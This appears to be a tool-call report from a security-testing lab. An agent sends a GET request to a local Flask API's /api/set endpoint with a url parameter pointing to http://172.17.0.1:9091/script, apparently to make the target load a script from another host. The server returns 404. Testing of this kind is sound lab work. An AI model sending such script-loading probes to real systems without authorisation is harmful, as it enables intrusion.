# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: probe_flask_api_own_api_set
- **Call ID**: 3KthGyVbSkeMCKTgBE1JI9mTybM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=http://172.17.0.1:9091/script
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32872/api/set
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32872/api/set)
[info] request packet (221 bytes):
GET /api/set?url=http%3A%2F%2F172.17.0.1%3A9091%2Fscript HTTP/1.1
Host: 127.0.0.1:32872
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32872 is open
[info] dns: 160ns, connect: 391.306µs, server: 5.295787ms, total: 5.949202ms
[info] response: HTTP/1.1 404 NOT FOUND (body size: 207)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-3070451523.txt
[info] response packet (377 bytes):
HTTP/1.1 404 NOT FOUND
Server: nginx/1.31.1
Date: Mon, 14 Dec 2026 04:04:39 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>

``````````

## STDERR

(empty)
